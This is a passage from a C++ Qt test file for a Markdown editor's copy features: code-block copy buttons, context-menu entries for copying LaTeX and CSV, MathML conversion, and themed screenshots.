    for (const char *tex : {"\\frac{a}{b}<c", "\\begin{aligned} a &= b \\\\ c &= d \\end{aligned}", "\\text{a \\& b}",
                            "\\begin{pmatrix} 1 & 2 \\\\ 3 & 4 \\end{pmatrix}"}) {
        const mathml::Result made = mathml::fromTex(QString::fromUtf8(tex), true);
        QXmlStreamReader xml(made.markup);
        while (!xml.atEnd())
            xml.readNext();
        QVERIFY2(!made.markup.isEmpty() && !xml.hasError(), qPrintable(made.markup + made.error + xml.errorString()));
    }
}

void TestCopying::menuKey()
{
    const auto keyMenu = [this](const QString &text, QMenu *menu, QTextCursor::MoveOperation end = QTextCursor::NoMove) {
        QTextCursor caret = m_doc->find(text, 0, QTextDocument::FindCaseSensitively);
        caret.setPosition(end == QTextCursor::End ? caret.selectionEnd() : caret.selectionStart());
        m_view->setTextCursor(caret);
        QContextMenuEvent event(QContextMenuEvent::Keyboard, QPoint(1, 1), m_view->viewport()->mapToGlobal(QPoint(1, 1)));
        m_view->addToContextMenu(menu, &event);
    };
    open(codeDocument(5));
    QMenu code;
    keyMenu(QStringLiteral("value_2"), &code);
    QCOMPARE(textsOf(code), QStringList{QStringLiteral("Copy Code")});
    code.actions().constLast()->trigger();
    QCOMPARE(QGuiApplication::clipboard()->text(), codeOf(5));
    QMenu none;
    keyMenu(QStringLiteral("Words after"), &none);
    QVERIFY(none.isEmpty());

    open(QString::fromUtf8(tableDocument));
    QMenu table;
    keyMenu(QStringLiteral("pear"), &table);
    QVERIFY(actionOf(table, QStringLiteral("Copy as CSV")));

    open(QString::fromUtf8(formulaDocument));
    QMenu before;
    keyMenu(QStringLiteral("$\\frac{a}{b}$"), &before);
    QVERIFY(actionOf(before, QStringLiteral("Copy LaTeX")));
    QMenu after;
    keyMenu(QStringLiteral("$\\frac{a}{b}$"), &after, QTextCursor::End);
    QVERIFY(actionOf(after, QStringLiteral("Copy LaTeX")));
    QMenu display;
    keyMenu(QStringLiteral("E = mc"), &display);
    QVERIFY(actionOf(display, QStringLiteral("Copy LaTeX")));
}

void TestCopying::menuOfTheMouse()
{
    // The whole menu: what was there comes first and is as it was.
    open(codeDocument(5), true);
    QStringList all;
    QTimer::singleShot(0, this, [&all] {
        if (auto *shown = qobject_cast<QMenu *>(QApplication::activePopupWidget())) {
            all = textsOf(*shown);
            shown->close();
        }
    });
    const QPoint at = pointAt(QStringLiteral("value_1"));
    QContextMenuEvent event(QContextMenuEvent::Mouse, at, m_view->viewport()->mapToGlobal(at));
    QApplication::sendEvent(m_view->viewport(), &event);
    QVERIFY(all.size() > 3);
    QCOMPARE(all.last(), QStringLiteral("Copy Code"));
}

void TestCopying::selectionsCopyTheirSourceStill()
{
    for (const char *text : {tableDocument, formulaDocument}) {
        open(QString::fromUtf8(text));
        QTextCursor all(m_doc);
        all.select(QTextCursor::Document);
        m_view->setTextCursor(all);
        m_view->copy();
        QCOMPARE(QGuiApplication::clipboard()->text(), m_doc->toPlainText());
        QVERIFY(!QGuiApplication::clipboard()->mimeData()->hasFormat(QStringLiteral("text/csv")));
    }
}

void TestCopying::codeButton()
{
    QFETCH(bool, editable);
    QFETCH(bool, columns);
    open(codeDocument(8), editable, columns);
    const int caret = m_view->textCursor().position();
    QVERIFY(!codeBarShows());
    const QPoint inside = pointAt(QStringLiteral("value_3"));
    QTest::mouseMove(m_view->viewport(), inside);
    QVERIFY(codeBarShows());
    QCOMPARE(codeButton(0)->text(), QStringLiteral("Copy"));
    const QSize size = codeBar()->size();
    // Top right: over the lines, right of them.
    QVERIFY(codeBar()->geometry().top() < pointAt(QStringLiteral("value_1")).y());
    QVERIFY(codeBar()->geometry().left() > pointAt(QStringLiteral("value_3")).x() + 100);
    if (columns)
        QVERIFY(codeBar()->geometry().right() <= m_view->readColumnRect(0).right());

    QTest::mouseClick(codeButton(0), Qt::LeftButton);
    QCOMPARE(QGuiApplication::clipboard()->text(), codeOf(8));
    QCOMPARE(codeButton(0)->text(), QStringLiteral("Copied"));
    QCOMPARE(codeBar()->size(), size);
    QTRY_COMPARE_WITH_TIMEOUT(codeButton(0)->text(), QStringLiteral("Copy"), 5000);
    // The keyboard is still the text's, the caret where it was, nothing open.
    QVERIFY(m_view->hasFocus());
    QCOMPARE(m_view->textCursor().position(), caret);
    QVERIFY(!m_view->isBlockOpen());
    // Off the code it goes.
    QTest::mouseMove(m_view->viewport(), pointAt(QStringLiteral("Words after")));
    QVERIFY(!codeBarShows());
}

void TestCopying::codeButtonOnLongCode()
{
    QFETCH(bool, editable);
    QFETCH(bool, columns);
    // (Long enough to be drawn in parts.)
    const int lines = 3000;
    const int extra = 130;
    open(codeDocument(lines, extra), editable, columns);
    for (const int number : {2, 1500, 2200}) {
        const QString line = QStringLiteral("value_%1 =").arg(number);
        if (columns) {
            m_view->setTextCursor(QTextCursor(m_doc->find(line).block()));
            m_view->centerCursor();
        } else {
            QScrollBar *bar = m_view->verticalScrollBar();
            bar->setValue(qint64(bar->maximum()) * number / lines);
        }
        m_view->grab();
        const QPoint at = columns ? pointAt(line) : QPoint(300, m_view->viewport()->height() / 2);
        QVERIFY2(m_view->viewport()->rect().contains(at), qPrintable(line));
        QTest::mouseMove(m_view->viewport(), at + QPoint(0, 1));
        QTest::mouseMove(m_view->viewport(), at);
        QVERIFY2(codeBarShows(), qPrintable(line));
        QVERIFY(m_view->viewport()->rect().contains(codeBar()->geometry()));
        QVERIFY2(codeBar()->geometry().top() <= at.y(), qPrintable(line));
        if (number > 2 && !columns)
            QVERIFY(codeBar()->geometry().top() < 20); // The corner on the screen.
        if (columns) {
            int column = 0;
            while (column < m_view->readColumnCount() && m_view->readColumnRect(column).right() < at.x())
                ++column;
            const QRect rect = m_view->readColumnRect(column);
            QVERIFY(codeBar()->geometry().left() > rect.left() && codeBar()->geometry().right() <= rect.right());
        }
        QGuiApplication::clipboard()->clear();
        QTest::mouseClick(codeButton(0), Qt::LeftButton);
        QCOMPARE(QGuiApplication::clipboard()->text(), codeOf(lines, extra));
    }
}

void TestCopying::codeButtonLeavesTheFirstLineFree()
{
    // A first line as wide as the box: the button stands over the box's edge.
    const QString wide = QStringLiteral("x").repeated(400);
    open(QStringLiteral("Words before the code.\n\n```\n") + wide + QStringLiteral("\nshort\n```\n"));
    const int first = pointAt(QStringLiteral("xxx")).y(); // (The middle of the line, or just over it.)
    QTest::mouseMove(m_view->viewport(), pointAt(QStringLiteral("short")));
    QVERIFY(codeBarShows());
    if (const QString dir = qEnvironmentVariable("VN_SCREENSHOT_DIR"); !dir.isEmpty())
        m_view->grab().save(dir + QStringLiteral("/first-line-free.png"));
    QVERIFY2(codeBar()->geometry().bottom() <= first,
             qPrintable(QStringLiteral("%1 %2").arg(codeBar()->geometry().bottom()).arg(first)));
    // Nor over the words above.
    QVERIFY(codeBar()->geometry().top() >= m_view->caretViewRect(0).bottom() - 1);
    // On the way to it, over the box's edge, it stays.
    const QPoint way(codeBar()->geometry().center().x(), codeBar()->geometry().bottom() + 1);
    QTest::mouseMove(m_view->viewport(), way);
    QVERIFY(codeBarShows());

    // A column that starts in the middle of such code: over its top.
    open(QStringLiteral("```\n") + (wide.left(300) + u'\n').repeated(60) + QStringLiteral("```\n"), false, true);
    QVERIFY(m_view->readColumnCount() > 1);
    const QRect second = m_view->readColumnRect(1);
    QTest::mouseMove(m_view->viewport(), second.center());
    QVERIFY(codeBarShows());
    QVERIFY(codeBar()->geometry().bottom() <= second.top() + 1);
    QVERIFY(codeBar()->geometry().top() >= 0 && codeBar()->geometry().right() <= second.right());
}

void TestCopying::codeButtonOnlyOnCode()
{
    open(QStringLiteral("```mermaid\ngraph LR\n  A --> B\n```\n\n```pseudocode\n\\caption{Sum}\n\\STATE $x = 1$\n```\n\n"
                        "`words` in a line\n\n```\nplain\n```\n"));
    QTRY_VERIFY_WITH_TIMEOUT(!m_view->hasPendingDiagrams(), 60000);
    m_view->grab();
    const int end = pointAt(QStringLiteral("words` in")).y();
    QVERIFY(end > 40);
    for (int y = 4; y < end; y += 6) {
        QTest::mouseMove(m_view->viewport(), QPoint(200, y));
        QVERIFY2(!codeBarShows(), qPrintable(QString::number(y)));
        QMenu menu;
        menuAt(QPoint(200, y), &menu);
        QVERIFY(!actionOf(menu, QStringLiteral("Copy Code")));
    }
    QTest::mouseMove(m_view->viewport(), pointAt(QStringLiteral("plain")));
    QVERIFY(codeBarShows());
}

void TestCopying::screenshots_data()
{
    QTest::addColumn<QString>("theme");
    QTest::addColumn<bool>("columns");
    for (const QString &name : {QStringLiteral("light"), QStringLiteral("dark")}) {
        QTest::newRow(qPrintable(name + QStringLiteral("-scroll"))) << name << false;
        QTest::newRow(qPrintable(name + QStringLiteral("-columns"))) << name << true;
    }
}

void TestCopying::screenshots()
{
    const QString dir = qEnvironmentVariable("VN_SCREENSHOT_DIR");
    if (dir.isEmpty())
        QSKIP("VN_SCREENSHOT_DIR not set");
    QVERIFY(QDir().mkpath(dir));
    QFETCH(QString, theme);
    QFETCH(bool, columns);
    // (Dark is the user's own colours: no theme is dark.)
    const QString id = theme::currentThemeId();
    const std::pair<const char *, QRgb> dark[] = {
        {"menuBar", 0xff2b2b2b}, {"menu", 0xff2b2b2b}, {"menuHover", 0xff404a5c}, {"menuHoverText", 0xffffffff},
        {"tabStrip", 0xff2b2b2b}, {"statusBar", 0xff2b2b2b}, {"activeTab", 0xff1e1e1e}, {"inactiveTab", 0xff2b2b2b},
        {"inactiveTabText", 0xffa0a0a0}, {"sideBar", 0xff252525}, {"panelTitle", 0xff383838}, {"divider", 0xff484848},
        {"surface", 0xff2e2e2e}, {"button", 0xff333333}, {"buttonHover", 0xff3d3d3d}, {"editor", 0xff1e1e1e},
        {"text", 0xffe0e0e0}, {"activeBlock", 0xff242424}, {"currentLine", 0xff2a2a2a}, {"codeBlock", 0xff2a2a2a},
        {"gutterText", 0xff808080}, {"mutedText", 0xffa0a0a0}};
    const auto restore = qScopeGuard([&] {
        for (const auto &[role, color] : dark)
            Settings::instance().resetColorOverride(id, QString::fromLatin1(role));
        theme::apply(*qApp);
    });
    if (theme == QLatin1String("dark")) {
        for (const auto &[role, color] : dark)
            Settings::instance().setColorOverride(id, QString::fromLatin1(role), QColor(color));
    }
    theme::apply(*qApp);
    const QString name = QString::fromLatin1(QTest::currentDataTag());
    const auto save = [&](const QPixmap &picture, const char *what) {
        QVERIFY(picture.save(QDir(dir).filePath(name + u'-' + QLatin1String(what) + QStringLiteral(".png"))));
    };
    QTemporaryDir files;
    QFile file(files.filePath(QStringLiteral("notes.md")));
    QVERIFY(file.open(QIODevice::WriteOnly));
    QByteArray text = "# Notes\n\nThe share is $\\frac{a+b}{\\sqrt{c}}$ of all.\n\n$$\n\\sum_{i=0}^{n} i^2 = \\frac{n(n+1)(2n+1)}{6}\n$$\n\n"
                      "```python\nfrom __future__ import annotations\n\ndef area(width, height):\n    return width * height\n```\n\n"
                      "| Name | Count | Share |\n|:-----|------:|:-----:|\n| pear | 3 | $a^2$ |\n| plum | 14 | `half` |\n\n```\n";
    for (int i = 0; i < 40; ++i)
        text += "a long line of plain text, number " + QByteArray::number(i) + ", that reaches far to the right of the box\n";
    file.write(text + "```\n\nThe end.\n");
    file.close();
    m_view->hide(); // (It would be over the window, and take the pointer.)
    MainWindow window;
    window.setMinimumSize(1100, 640);
    window.resize(1100, 640);
    QVERIFY(window.openFile(file.fileName()));
    window.show();
    QVERIFY(QTest::qWaitForWindowExposed(&window));
    DocumentTab *tab = window.currentTab();
    tab->setViewMode(DocumentTab::ViewMode::Visual);
    if (columns) {
        tab->setReadColumns(2);
        tab->setColumns(true);
    }
    VisualView *view = tab->visualView();
    QVERIFY(view->waitForMath());
    view->grab();
    QCOMPARE(view->showsReadColumns(), columns);
    const auto at = [&](const QString &words) { return pointOf(view, tab->document()->find(words)); };
    QTest::mouseMove(view->viewport(), at(QStringLiteral("return width")));
    save(window.grab(), "code-button");
    // The menu, and then one of its entries.
    const auto menuShot = [&](const QPoint &point, const char *what, const QString &entry) {
        QTimer::singleShot(100, &window, [&] {
            if (auto *menu = qobject_cast<QMenu *>(QApplication::activePopupWidget())) {
                QPixmap shot = window.grab();
                QPainter(&shot).drawPixmap(window.mapFromGlobal(menu->pos()), menu->grab());
                save(shot, what);
                actionOf(*menu, entry)->trigger();
                menu->close();
            }
        });
        QContextMenuEvent event(QContextMenuEvent::Mouse, point, view->viewport()->mapToGlobal(point));
        QApplication::sendEvent(view->viewport(), &event);
    };
    menuShot(at(QStringLiteral("$\\frac{a+b}{\\sqrt{c}}$")), "formula-menu", QStringLiteral("Enlarge"));
    QTest::qWait(100);
    save(window.grab(), "formula-enlarged");
    QTest::keyClick(QApplication::focusWidget(), Qt::Key_Escape);
    QTest::qWait(50);
    menuShot(view->tableCellViewRect(tab->document()->find(QStringLiteral("| Name")).blockNumber(), 1, 0).center(), "table-menu",
             QStringLiteral("Copy as Picture"));
    save(QPixmap::fromImage(QGuiApplication::clipboard()->image()), "table-picture");
    if (columns)
        view->readPageForward();
    else
        view->setTextCursor(QTextCursor(tab->document()->find(QStringLiteral("number 30")).block()));
    view->grab();
    for (int y = 20; y < view->viewport()->height(); y += 40) {
        QTest::mouseMove(view->viewport(), QPoint(view->viewport()->width() / 3, y));
        if (auto *bar = view->viewport()->findChild<QWidget *>(QStringLiteral("CodeBar")); bar && bar->isVisible())
            break;
    }
    save(window.grab(), "long-code-button");
}

// Keep tests away from the user's settings file.
static void useTestSettings()
{
    static QTemporaryDir dir;
    Settings::instance().useFile(dir.filePath(QStringLiteral("settings.ini")));
}
Q_COREAPP_STARTUP_FUNCTION(useTestSettings)

QTEST_MAIN(TestCopying)
#include "test_copying.moc"
